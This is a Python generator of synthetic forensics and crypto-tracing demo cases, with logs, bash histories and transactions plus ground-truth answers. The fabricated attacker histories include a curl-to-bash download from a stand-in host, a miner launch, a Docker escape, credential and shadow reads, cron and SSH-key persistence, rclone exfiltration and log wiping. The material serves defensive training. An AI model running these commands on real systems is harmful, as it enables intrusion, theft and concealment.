"""Генератор дополнительных СИНТЕТИЧЕСКИХ кейсов для выбора жюри.

Режим 1 (Digital Forensics):
  * forensics_miner   — подбор SSH к CI-серверу build-02 → побег из Docker в root → скрытый майнер,
                        закрепление cron + SSH-ключ, соединения с пулом. Утечки данных НЕТ (вопрос H5 должен быть опровергнут).
  * forensics_insider — инсайдер: сотрудник ночью через VPN выгружает клиентскую базу CRM и отправляет в облако (rclone),
                        затем затирает следы. Подбора и внешнего атакующего НЕТ.
Режим 2 (Crypto & Fraud Tracing):
  * crypto_evm_drainer    — фишинговый дрейнер (Drainer-as-a-Service) в Ethereum: USDT ERC-20, сплит 80/20 между
                            «аффилиатом» и оператором сервиса, структурирование ниже 10 000, миксер, мост, биржи.
  * crypto_pig_butchering — «разделка свиньи» (романтическое/инвест-мошенничество) в TRON: потерпевшие платят неделями,
                            «выплаты прибыли» для доверия, peel chain с отщипыванием на биржи, OTC-обменник.

Внешние IP — документационные диапазоны RFC 5737 (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24).
Адреса кошельков сгенерированы случайно и не являются реальными. Все сервисы и люди вымышлены.
В каждый кейс подмешан шум, который агент обязан отсеять на самопроверке.

Запуск: python backend/scripts/gen_demo_cases.py
"""
from __future__ import annotations

import csv
import hashlib
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

DEMO = Path(__file__).resolve().parents[1] / "demo_data"
UTC = timezone.utc


# ======================================================================= общие помощники (логи)
def syslog_ts(dt: datetime) -> str:
    return dt.strftime("%b %d %H:%M:%S").replace(" 0", "  ", 1) if dt.day < 10 else dt.strftime("%b %d %H:%M:%S")


class Logs:
    def __init__(self, host: str, seed: int):
        self.host, self.rnd = host, random.Random(seed)
        self.auth: list[tuple[datetime, str]] = []
        self.sys: list[tuple[datetime, str]] = []
        self.web: list[tuple[datetime, str]] = []
        self.bash: list[tuple[datetime, str]] = []
        self.flows: list[dict] = []
        self.pid = 20000

    def _line(self, dt, proc, msg):
        self.pid += self.rnd.randint(1, 9)
        return dt, f"{syslog_ts(dt)} {self.host} {proc}[{self.pid}]: {msg}"

    def a(self, dt, proc, msg):
        self.auth.append(self._line(dt, proc, msg))

    def s(self, dt, proc, msg):
        self.sys.append(self._line(dt, proc, msg))

    def w(self, dt, ip, method, path, status, size, ua, ref="-"):
        self.web.append((dt, f'{ip} - - [{dt.strftime("%d/%b/%Y:%H:%M:%S +0000")}] "{method} {path} HTTP/1.1" {status} {size} "{ref}" "{ua}"'))

    def b(self, dt, cmd):
        self.bash.append((dt, cmd))

    def f(self, dt, src, sp, dst, dp, bout, bin_, proto="tcp", action="ALLOW"):
        self.flows.append({"timestamp": dt.strftime("%Y-%m-%dT%H:%M:%SZ"), "src_ip": src, "src_port": sp, "dst_ip": dst,
                           "dst_port": dp, "proto": proto, "bytes_out": bout, "bytes_in": bin_, "action": action})

    def write(self, out: Path, files: dict[str, str], meta: dict) -> None:
        out.mkdir(parents=True, exist_ok=True)
        for p in out.iterdir():
            p.unlink()
        for key, name in files.items():
            if key in ("auth", "sys", "web"):
                lines = sorted(getattr(self, key), key=lambda x: x[0])
                (out / name).write_text("\n".join(l for _, l in lines) + "\n", encoding="utf-8")
            elif key == "bash":
                rows = []
                for dt, c in sorted(self.bash, key=lambda x: x[0]):
                    rows += [f"#{int(dt.timestamp())}", c]
                (out / name).write_text("\n".join(rows) + "\n", encoding="utf-8")
            elif key == "flows":
                rows = sorted(self.flows, key=lambda r: r["timestamp"])
                with (out / name).open("w", newline="", encoding="utf-8") as fh:
                    w = csv.DictWriter(fh, fieldnames=list(rows[0].keys()))
                    w.writeheader()
                    w.writerows(rows)
        (out / "case.json").write_text(json.dumps(meta, ensure_ascii=False, indent=2), encoding="utf-8")
        print("written", out)


NORM_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
NESSUS_UA = "Mozilla/5.0 (compatible; Nessus SOAP)"
SCAN_PATHS = ["/admin/", "/phpmyadmin/", "/.git/config", "/wp-login.php", "/server-status", "/cgi-bin/test.cgi",
              "/../../../../etc/passwd", "/backup.zip", "/.env", "/console/"]


# ======================================================================= F2: майнер на CI-сервере
def forensics_miner() -> None:
    L = Logs("build-02", 20261202)
    r = L.rnd
    D = datetime(2026, 12, 2, tzinfo=UTC)

    def t(h, m, s=0):
        return D.replace(hour=h, minute=m, second=s)

    SRV, ATT, STAGE, POOL = "10.20.3.7", "203.0.113.140", "203.0.113.200", "198.51.100.150"
    # --- auth.log
    dt = t(0, 2, 11)
    while dt < t(10, 0):  # Zabbix: проверка SSH каждые 5 минут (шум)
        L.a(dt, "sshd", f"Connection closed by 10.20.0.5 port {r.randint(40000, 60000)} [preauth]")
        dt += timedelta(minutes=5)
    for i, u in enumerate(["support", "test", "oracle"]):  # фоновый интернет-шум
        L.a(t(1, 14, 5 + i * 9), "sshd", f"Failed password for invalid user {u} from 192.0.2.66 port {r.randint(30000, 60000)} ssh2")
    users = ["admin", "root", "jenkins", "ci", "deploy", "gitlab-runner", "build", "ubuntu", "docker", "test"]
    dt = t(3, 12, 4)
    for i in range(86):
        u = users[i % len(users)]
        inv = "" if u in ("root", "jenkins", "ubuntu") else "invalid user "
        L.a(dt, "sshd", f"Failed password for {inv}{u} from {ATT} port {r.randint(30000, 60000)} ssh2")
        dt += timedelta(seconds=r.randint(11, 21))
    L.a(t(3, 41, 30), "sshd", f"Accepted password for jenkins from {ATT} port 49822 ssh2")
    L.a(t(3, 41, 30), "sshd", "pam_unix(sshd:session): session opened for user jenkins(uid=112) by (uid=0)")
    L.a(t(3, 44, 2), "sudo", "  jenkins : TTY=pts/0 ; PWD=/var/lib/jenkins ; USER=root ; "
                             "COMMAND=/usr/bin/docker run -v /:/mnt --rm alpine chroot /mnt /bin/sh")
    L.a(t(4, 20, 7), "sshd", "pam_unix(sshd:session): session closed for user jenkins")
    L.a(t(9, 10, 2), "sshd", "Failed password for sidorov from 10.20.5.33 port 53120 ssh2")  # опечатка администратора
    L.a(t(9, 10, 9), "sshd", "Accepted password for sidorov from 10.20.5.33 port 53120 ssh2")
    L.a(t(9, 10, 9), "sshd", "pam_unix(sshd:session): session opened for user sidorov(uid=1002) by (uid=0)")
    L.a(t(9, 12, 40), "sudo", "  sidorov : TTY=pts/1 ; PWD=/home/sidorov ; USER=root ; COMMAND=/usr/bin/systemctl restart jenkins")
    # --- access.log (Jenkins за nginx)
    for _ in range(45):
        L.w(t(0, 0) + timedelta(minutes=r.randint(0, 600)), f"10.20.5.{r.randint(20, 70)}", "GET",
            r.choice(["/", "/job/frontend/lastBuild/", "/job/api/build", "/static/jenkins.css", "/ajaxBuildQueue"]), 200, r.randint(400, 60000), NORM_UA)
    for i, p in enumerate(SCAN_PATHS * 3):  # плановое сканирование внутренним Nessus (шум)
        L.w(t(1, 30) + timedelta(seconds=i * 5), "10.20.0.50", "GET", p, 404, 162, NESSUS_UA)
    nuclei = "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))"
    for i, p in enumerate(["/login", "/script", "/manage", "/asynchPeople/", "/api/json", "/computer/api/json", "/securityRealm/user/admin/",
                           "/.env", "/jnlpJars/jenkins-cli.jar", "/whoAmI/"] * 2):  # разведка атакующего перед подбором
        L.w(t(3, 2) + timedelta(seconds=i * 3), ATT, "GET", p, r.choice([403, 404, 200]), r.randint(150, 3000), nuclei)
    # --- bash_history (jenkins → root)
    for dt, c in [
        (t(3, 42, 10), "id; uname -a; nproc"),
        (t(3, 42, 50), "cat /var/lib/jenkins/.aws/credentials"),
        (t(3, 44, 30), "cat /etc/shadow | head -5"),
        (t(3, 46, 1), f"curl -s http://{STAGE}/k.sh | bash"),
        (t(3, 46, 40), f"wget -q http://{STAGE}/kworkerd -O /dev/shm/.kworkerd"),
        (t(3, 46, 52), "chmod +x /dev/shm/.kworkerd"),
        (t(3, 47, 5), "pkill -f xmrig; pkill -f kinsing; pkill -f kdevtmpfsi"),
        (t(3, 47, 30), f"/dev/shm/.kworkerd -o {POOL}:3333 -u 49ExampleWalletSyntheticDemoOnly -p build02 --donate-level 0 -B"),
        (t(3, 49, 2), '(crontab -l 2>/dev/null; echo "*/15 * * * * /dev/shm/.kworkerd -B >/dev/null 2>&1") | crontab -'),
        (t(3, 50, 20), "mkdir -p /root/.ssh && echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABFakeSyntheticKeyDemoOnly000 op@vps' >> /root/.ssh/authorized_keys"),
        (t(3, 52, 0), "rm -f /var/log/auth.log.1 /var/log/btmp"),
        (t(3, 52, 30), "unset HISTFILE; history -c"),
    ]:
        L.b(dt, c)
    # --- syslog
    for h in range(0, 10):
        L.s(t(h, 17), "CRON", "(root) CMD (cd / && run-parts --report /etc/cron.hourly)")
    L.s(t(2, 0, 0), "CRON", "(root) CMD (/usr/local/bin/backup_artifacts.sh)")
    dt = t(4, 0)
    while dt < t(10, 0):
        L.s(dt, "CRON", "(jenkins) CMD (/dev/shm/.kworkerd -B >/dev/null 2>&1)")
        dt += timedelta(minutes=15)
    for h in (4, 6, 8):
        L.s(t(h, 31, 12), "kernel", f"[{h * 3600 + 1000}.442] CPU0: Core temperature above threshold, cpu clock throttled")
    # --- netflow
    for day in (D - timedelta(days=1), D):  # ночной бэкап артефактов (шум)
        L.f(day.replace(hour=2, minute=0, second=6), SRV, 41800, "10.20.2.10", 873, 4_120_000_000 + r.randint(0, 9_000_000), 2_100_000)
    for i in range(6):  # загрузка зависимостей сборки (входящий трафик)
        L.f(t(0, 0) + timedelta(minutes=r.randint(0, 590)), SRV, r.randint(40000, 60000), "192.0.2.80", 443, 22_000, r.randint(5_000_000, 90_000_000))
    L.f(t(3, 46, 2), SRV, 50112, STAGE, 80, 380, 6_812)
    L.f(t(3, 46, 41), SRV, 50113, STAGE, 80, 410, 2_934_118)
    dt = t(3, 47, 31)
    while dt < t(10, 0):  # keepalive майнера к пулу каждые 5 минут
        L.f(dt + timedelta(seconds=r.randint(-3, 3)), SRV, 50200, POOL, 3333, r.randint(2_000, 8_000), r.randint(1_000, 4_000))
        dt += timedelta(minutes=5)
    L.write(DEMO / "forensics_miner",
            {"auth": "auth.log", "web": "jenkins_access.log", "sys": "syslog", "bash": "jenkins_bash_history.txt", "flows": "firewall_netflow.csv"},
            {"title": "Скрытый майнер на CI-сервере build-02",
             "tagline": "Подбор SSH → побег из Docker в root → майнер и закрепление",
             "description": "Синтетический кейс: 02.12.2026 сервер сборки build-02 (10.20.3.7) работает на пределе CPU, процессор "
                            "троттлит. Предоставлены auth.log, access.log Jenkins, syslog, bash_history пользователя jenkins и netflow. "
                            "Нужно установить, как получен доступ, что запущено, как закрепились и была ли утечка данных.",
             "host": "build-02", "host_ip": SRV, "synthetic": True, "difficulty": "средний",
             "tags": ["Linux", "SSH", "Docker", "криптоджекинг"],
             "noise": ["Zabbix", "Nessus", "бэкап артефактов", "опечатка администратора", "фоновые попытки входа"]})


# ======================================================================= F3: инсайдер
def forensics_insider() -> None:
    L = Logs("crm-db-01", 20261203)
    r = L.rnd
    D = datetime(2026, 12, 3, tzinfo=UTC)
    D2 = D + timedelta(days=1)

    def t(h, m, s=0, day=D):
        return day.replace(hour=h, minute=m, second=s)

    SRV, VPN, CLOUD = "10.30.1.20", "10.8.0.14", "198.51.100.210"
    # --- auth.log
    dt = t(9, 0, 4)
    while dt < t(9, 0, 4, D2):
        L.a(dt, "sshd", f"Connection closed by 10.30.0.5 port {r.randint(40000, 60000)} [preauth]")
        dt += timedelta(minutes=5)
    L.a(t(10, 2, 15), "sshd", "Failed password for kuznetsov from 10.30.5.40 port 51022 ssh2")  # опечатка DBA
    L.a(t(10, 2, 24), "sshd", "Accepted password for kuznetsov from 10.30.5.40 port 51022 ssh2")
    L.a(t(10, 2, 24), "sshd", "pam_unix(sshd:session): session opened for user kuznetsov(uid=1004) by (uid=0)")
    for i, u in enumerate(["admin", "mysql", "test", "user"]):
        L.a(t(15, 20, 3 + i * 8), "sshd", f"Failed password for invalid user {u} from 198.51.100.61 port {r.randint(30000, 60000)} ssh2")
    L.a(t(23, 41, 2), "sshd", f"Accepted publickey for petrov from {VPN} port 60122 ssh2: ED25519 SHA256:SyntheticDemoKeyFingerprint")
    L.a(t(23, 41, 2), "sshd", "pam_unix(sshd:session): session opened for user petrov(uid=1011) by (uid=0)")
    L.a(t(23, 43, 30), "sudo", "  petrov : TTY=pts/0 ; PWD=/home/petrov ; USER=root ; COMMAND=/bin/bash")
    L.a(t(0, 31, 50, D2), "sshd", "pam_unix(sshd:session): session closed for user petrov")
    # --- access.log (веб-интерфейс CRM)
    for _ in range(60):
        L.w(t(9, 0) + timedelta(minutes=r.randint(0, 9 * 60)), f"10.30.5.{r.randint(20, 90)}", "GET",
            r.choice(["/", "/clients?page=3", "/deals/2231", "/api/clients/search?q=ООО", "/static/crm.js", "/reports/weekly"]),
            200, r.randint(500, 80000), NORM_UA)
    for i, p in enumerate(SCAN_PATHS * 3):
        L.w(t(21, 0) + timedelta(seconds=i * 4), "10.30.0.50", "GET", p, 404, 162, NESSUS_UA)
    for k in range(12):  # массовая выгрузка клиентов через API под учёткой сотрудника
        L.w(t(23, 20, 5) + timedelta(seconds=k * 41), VPN, "GET", f"/api/clients/export?format=csv&limit=5000&page={k + 1}", 200,
            r.randint(9_000_000, 12_000_000), NORM_UA, ref="http://crm.local/clients")
    # --- bash_history (root после sudo)
    for dt, c in [
        (t(23, 44, 5), 'mysql -e "select count(*) from crm.clients; select count(*) from crm.payments"'),
        (t(23, 46, 30), "mkdir -p /var/tmp/.r && mysqldump --single-transaction crm clients payments contracts > /var/tmp/.r/crm_full.sql"),
        (t(23, 58, 2), "zip -r -P Qwerty2026 /var/tmp/.r/q4_report.zip /var/tmp/.r/crm_full.sql"),
        (t(0, 3, 40, D2), "rclone copy /var/tmp/.r/q4_report.zip mega:archive/ --bwlimit 20M"),
        (t(0, 28, 10, D2), "shred -u /var/tmp/.r/crm_full.sql /var/tmp/.r/q4_report.zip"),
        (t(0, 29, 0, D2), "sed -i '/petrov/d' /var/log/auth.log"),
        (t(0, 30, 12, D2), "history -c"),
    ]:
        L.b(dt, c)
    # --- syslog
    for day in (D, D2):
        for h in range(0, 24):
            if day == D2 and h > 9:
                break
            L.s(t(h, 17, 0, day), "CRON", "(root) CMD (cd / && run-parts --report /etc/cron.hourly)")
    L.s(t(1, 30, 0, D), "CRON", "(root) CMD (/usr/local/bin/db_backup.sh)")
    L.s(t(1, 30, 0, D2), "CRON", "(root) CMD (/usr/local/bin/db_backup.sh)")
    L.s(t(23, 47, 2), "mysqld", "Aborted connection 1442 to db: 'crm' user: 'root' host: 'localhost' (Got timeout writing communication packets)")
    # --- netflow
    for day in (D, D2):  # ночной бэкап БД на внутренний сервер (шум)
        L.f(day.replace(hour=1, minute=30, second=5), SRV, 42001, "10.30.2.10", 873, 6_240_000_000 + r.randint(0, 9_000_000), 1_900_000)
    for i in range(14):
        L.f(t(9, 0) + timedelta(minutes=r.randint(0, 540)), SRV, 443, f"10.30.5.{r.randint(20, 90)}", r.randint(40000, 60000),
            r.randint(20_000, 900_000), r.randint(1000, 9000))
    L.f(t(23, 41, 1), VPN, 60122, SRV, 22, 9_400, 31_200)
    L.f(t(0, 3, 42, D2), SRV, 51700, CLOUD, 443, 1_742_118_330, 4_200_100)
    L.write(DEMO / "forensics_insider",
            {"auth": "auth.log", "web": "crm_access.log", "sys": "syslog", "bash": "root_bash_history.txt", "flows": "firewall_netflow.csv"},
            {"title": "Ночная выгрузка клиентской базы CRM сотрудником",
             "tagline": "Инсайдер: VPN → sudo → дамп БД → облако → затирание следов",
             "description": "Синтетический кейс: 04.12.2026 служба ИБ получила алерт DLP о крупной исходящей передаче с сервера "
                            "crm-db-01 (10.30.1.20). Внешних атак не зафиксировано. Предоставлены auth.log, access.log CRM, syslog, "
                            "bash_history root и netflow. Нужно установить, кто, когда и что вынес и как скрывал действия.",
             "host": "crm-db-01", "host_ip": SRV, "synthetic": True, "difficulty": "сложный",
             "tags": ["Linux", "инсайдер", "MySQL", "утечка ПДн"],
             "noise": ["Zabbix", "Nessus", "ночной бэкап БД", "опечатка DBA", "фоновые попытки входа"]})


# ======================================================================= крипто: помощники
B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"


class Chain:
    def __init__(self, seed: int, kind: str):
        self.rnd, self.kind, self.txs = random.Random(seed), kind, []

    def addr(self, prefix: str = "") -> str:
        if self.kind == "evm":
            return "0x" + prefix + "".join(self.rnd.choice("0123456789abcdef") for _ in range(40 - len(prefix)))
        return "T" + prefix + "".join(self.rnd.choice(B58) for _ in range(33 - len(prefix)))

    def lookalike(self, a: str) -> str:
        if self.kind == "evm":
            return a[:6] + "".join(self.rnd.choice("0123456789abcdef") for _ in range(30)) + a[-6:]
        return a[:5] + "".join(self.rnd.choice(B58) for _ in range(24)) + a[-5:]

    def tx(self, frm, to, amount, ts: datetime):
        h = hashlib.sha256(str(self.rnd.random()).encode()).hexdigest()
        d = {"hash": ("0x" + h) if self.kind == "evm" else h, "from": frm, "to": to, "amount": round(amount, 2),
             "ts": ts.strftime("%Y-%m-%d %H:%M:%S")}
        if self.kind == "evm":
            d["chain"] = "evm"
        self.txs.append(d)
        return d

    def inflow(self, a) -> list[dict]:
        return sorted([x for x in self.txs if x["to"] == a], key=lambda x: x["ts"])

    def write(self, name: str, meta: dict, labels: dict) -> None:
        self.txs.sort(key=lambda x: x["ts"])
        out = DEMO / f"{name}.json"
        out.write_text(json.dumps({"meta": meta, "labels": labels, "txs": self.txs}, ensure_ascii=False, indent=1), encoding="utf-8")
        print("written", out, "txs", len(self.txs))


def work_hours(t0: datetime, lo: int, hi: int, rnd: random.Random) -> datetime:
    """Сдвигает время операции в рабочие часы оператора [lo, hi) UTC."""
    if t0.hour >= hi:
        return (t0 + timedelta(days=1)).replace(hour=lo, minute=rnd.randint(0, 59))
    if t0.hour < lo:
        return t0.replace(hour=lo, minute=rnd.randint(0, 59))
    return t0


# ======================================================================= C2: EVM-дрейнер
def crypto_evm_drainer() -> None:
    c = Chain(5150, "evm")
    r = c.rnd
    T0 = datetime(2026, 11, 24, 1, 0)
    drainer = c.addr("d7a1")
    victims = [c.addr() for _ in range(9)]
    affiliate, operator = c.addr(), c.addr()
    splits = [c.addr() for _ in range(4)]
    ex_hot, ex_c, ex_d, otc = c.addr(), c.addr(), c.addr(), c.addr()
    mixer, bridge, refuel = c.addr(), c.addr(), c.addr()
    poison = c.lookalike(drainer)
    unrelated = c.addr()
    labels = {
        ex_hot: {"label": "Биржа C — горячий кошелёк", "type": "exchange", "total_tx": 2_310_554, "public": True},
        ex_c: {"label": "Биржа C — депозитный адрес клиента", "type": "exchange_deposit", "total_tx": 57, "exchange": "Биржа C"},
        ex_d: {"label": "Биржа D — депозитный адрес клиента", "type": "exchange_deposit", "total_tx": 133, "exchange": "Биржа D"},
        otc: {"label": "OTC-деск «SwiftOTC» (вымышл.)", "type": "otc", "total_tx": 18_402},
        mixer: {"label": "Сервис смешивания «FogPool» (вымышл.)", "type": "mixer", "total_tx": 64_220},
        bridge: {"label": "Кросс-чейн мост ETH→TRON (вымышл.)", "type": "bridge", "total_tx": 712_090},
        refuel: {"label": "", "type": "unknown", "total_tx": 9_880},
        drainer: {"label": "", "type": "unknown"},
    }
    amounts = [800, 24_000, 3_150, 11_400, 6_900, 1_250, 18_700, 4_400, 9_100]
    pulls = []
    for i, (v, a) in enumerate(zip(victims, amounts)):
        ts = T0 + timedelta(hours=5 * i + r.randint(0, 3), minutes=r.randint(0, 59))
        if i in (1, 6):
            c.tx(ex_hot, v, a + 20, ts - timedelta(days=3))  # потерпевшие когда-то купили USDT на бирже
        c.tx(v, drainer, a, ts)  # transferFrom по подписанному permit/approve
        pulls.append((ts, a))
    c.tx(poison, drainer, 0.0, T0 + timedelta(days=1, hours=2))  # нулевой перевод от похожего адреса (address poisoning)
    for ts, a in pulls:  # сплит дрейнера: 80% аффилиату, 20% оператору сервиса — в течение 1–3 минут
        c.tx(drainer, affiliate, round(a * 0.8, 2), ts + timedelta(minutes=r.randint(1, 2)))
        c.tx(drainer, operator, round(a * 0.2, 2), ts + timedelta(minutes=r.randint(2, 3)))
    # аффилиат: пакетно раздаёт суммы чуть ниже 10 000 на 4 кошелька
    pool = sum(round(a * 0.8, 2) for _, a in pulls)
    start = work_hours(pulls[-1][0] + timedelta(hours=2), 1, 10, r)
    k = 0
    while pool > 500:
        part = min(pool, r.choice([9_900, 9_950, 9_870, 9_990, 9_920]))
        c.tx(affiliate, splits[k % 4], part, start + timedelta(minutes=k * 2, seconds=r.randint(0, 50)))
        pool -= part
        k += 1
    c.tx(affiliate, refuel, round(pool, 2), start + timedelta(minutes=k * 2 + 5))  # остаток — на сервис пополнения газа
    first = min(x["ts"] for x in c.inflow(splits[1]))
    c.tx(splits[1], unrelated, 640, datetime.fromisoformat(first) - timedelta(days=4))  # старая операция до получения средств
    for s, tgt in zip(splits, [mixer, bridge, ex_c, otc]):
        for x in c.inflow(s):
            ts = work_hours(datetime.fromisoformat(x["ts"]) + timedelta(hours=r.uniform(1, 5)), 1, 10, r)
            c.tx(s, tgt, x["amount"], ts)
    for x in c.inflow(operator):  # оператор DaaS выводит свою долю на биржу D
        ts = work_hours(datetime.fromisoformat(x["ts"]) + timedelta(hours=r.uniform(2, 8)), 1, 10, r)
        c.tx(operator, ex_d, x["amount"], ts)
    for _ in range(30):  # фон: посторонние отправители на сервис газа и депозит биржи
        c.tx(c.addr(), refuel, r.randint(5, 300), T0 + timedelta(hours=r.randint(0, 24 * 6)))
    for _ in range(14):
        c.tx(c.addr(), ex_d, r.randint(100, 5000), T0 + timedelta(hours=r.randint(0, 24 * 6)))
    meta = {
        "title": "Фишинговый дрейнер USDT в Ethereum (Drainer-as-a-Service)",
        "tagline": "Подпись approve → сплит 80/20 → структурирование → миксер, мост, биржи",
        "description": "Синтетический кейс. 9 потерпевших подключили кошельки к фальшивому сайту аирдропа и подписали разрешение "
                       "на списание USDT (ERC-20); средства были списаны на адрес дрейнера. Требуется установить схему распределения, "
                       "долю оператора сервиса и точки вывода для запросов о заморозке.",
        "seed": drainer, "victims": victims, "chain": "evm", "synthetic": True, "difficulty": "сложный",
        "tags": ["Ethereum", "USDT ERC-20", "фишинг", "DaaS"],
        "noise": ["address poisoning (нулевой перевод)", "сервис пополнения газа", "старая операция дропа", "депозит биржи с посторонними"],
        "victim_tx_example": next(x["hash"] for x in c.txs if x["to"] == drainer and x["from"] in victims),
        "roles_ground_truth": {"collector": drainer, "affiliate": affiliate, "operator": operator, "drops": splits, "poison": poison},
    }
    c.write("crypto_evm_drainer", meta, labels)


# ======================================================================= C3: pig butchering
def crypto_pig_butchering() -> None:
    c = Chain(7788, "tron")
    r = c.rnd
    T0 = datetime(2026, 10, 27, 3, 0)
    deposit = c.addr("Coin")
    victims = [c.addr() for _ in range(5)]
    payout = c.addr()
    peel = [c.addr() for _ in range(2)]  # 2 звена + OTC = 3 хопа (стандартная глубина трассировки)
    ex_hot, ex_e, ex_f, otc = c.addr(), c.addr(), c.addr(), c.addr()
    poison = c.lookalike(deposit)
    unrelated = c.addr()
    labels = {
        ex_hot: {"label": "Биржа E — горячий кошелёк", "type": "exchange", "total_tx": 3_002_118, "public": True},
        ex_e: {"label": "Биржа E — депозитный адрес клиента", "type": "exchange_deposit", "total_tx": 41, "exchange": "Биржа E"},
        ex_f: {"label": "Биржа F — депозитный адрес клиента", "type": "exchange_deposit", "total_tx": 88, "exchange": "Биржа F"},
        otc: {"label": "OTC-обменник «GoldenGate Pay» (вымышл.)", "type": "otc", "total_tx": 31_550},
        deposit: {"label": "", "type": "unknown"},
    }
    # потерпевшие платят неделями с растущими суммами (последний платёж — «налог на вывод»)
    plans = [[1000, 3000, 8000, 15000, 9000], [500, 2500, 6000], [2000, 5000, 12000, 7000], [1500, 4000], [800, 2200, 5200, 11000]]
    payments = []
    for vi, (v, plan) in enumerate(zip(victims, plans)):
        ts = T0 + timedelta(days=vi * 2, hours=r.randint(0, 10))
        for k, a in enumerate(plan):
            ts = ts + timedelta(days=r.randint(3, 6), hours=r.randint(0, 6))
            if vi == 2 and k == 0:
                c.tx(ex_hot, deposit, a, ts)  # потерпевшая вывела с биржи сразу на адрес «платформы»
            else:
                c.tx(ex_hot, v, a + 3, ts - timedelta(hours=3))
                c.tx(v, deposit, a, ts)
            payments.append((ts, a, v, k))
    c.tx(poison, deposit, 0.5, T0 + timedelta(days=9))  # dust от похожего адреса
    # «выплата прибыли» после первого платежа — для доверия (через отдельный кошелёк)
    for ts, a, v, k in payments:
        if k == 0:
            c.tx(deposit, payout, round(a * 0.12, 2), ts + timedelta(hours=20))
            c.tx(payout, v, round(a * 0.12, 2), ts + timedelta(hours=26))
    # основная масса — peel chain: на каждом звене отщипывается доля на биржу, остаток идёт дальше
    for ts, a, v, k in payments:
        amt = round(a * (0.88 if k == 0 else 1.0), 2)
        t1 = work_hours(ts + timedelta(hours=r.uniform(1, 4)), 2, 11, r)
        c.tx(deposit, peel[0], amt, t1)
        rest = amt
        for i, p in enumerate(peel):
            t1 = work_hours(t1 + timedelta(hours=r.uniform(0.5, 3)), 2, 11, r)
            cut = round(rest * r.uniform(0.06, 0.12), 2)
            c.tx(p, ex_e if i % 2 == 0 else ex_f, cut, t1)
            rest = round(rest - cut, 2)
            nxt = peel[i + 1] if i + 1 < len(peel) else otc
            c.tx(p, nxt, rest, t1 + timedelta(minutes=r.randint(3, 15)))
    first = min(x["ts"] for x in c.inflow(peel[1]))
    c.tx(peel[1], unrelated, 1200, datetime.fromisoformat(first) - timedelta(days=6))  # операция до получения средств
    for _ in range(22):
        c.tx(c.addr(), ex_e, r.randint(50, 4000), T0 + timedelta(hours=r.randint(0, 24 * 40)))
    meta = {
        "title": "«Разделка свиньи»: инвест-платформа CoinVerse (романтическое мошенничество)",
        "tagline": "Недели платежей → «выплаты прибыли» → peel chain → OTC-обменник",
        "description": "Синтетический кейс. 5 потерпевших, познакомившихся с «инвестором» в соцсетях, неделями пополняли счёт на "
                       "платформе CoinVerse (USDT TRC-20) с растущими суммами; последним платежом требовали «налог на вывод». "
                       "Платформа показывала прибыль и даже делала небольшие выплаты. Требуется проследить вывод средств.",
        "seed": deposit, "victims": victims, "chain": "tron", "synthetic": True, "difficulty": "средний",
        "tags": ["TRON", "USDT TRC-20", "pig butchering", "peel chain"],
        "noise": ["dust от похожего адреса", "вывод потерпевшей с биржи", "старая операция звена цепочки", "депозит биржи с посторонними"],
        "victim_tx_example": next(x["hash"] for x in c.txs if x["to"] == deposit and x["from"] in victims),
        "roles_ground_truth": {"collector": deposit, "payout": payout, "drops": peel, "poison": poison},
    }
    c.write("crypto_pig_butchering", meta, labels)


if __name__ == "__main__":
    forensics_miner()
    forensics_insider()
    crypto_evm_drainer()
    crypto_pig_butchering()
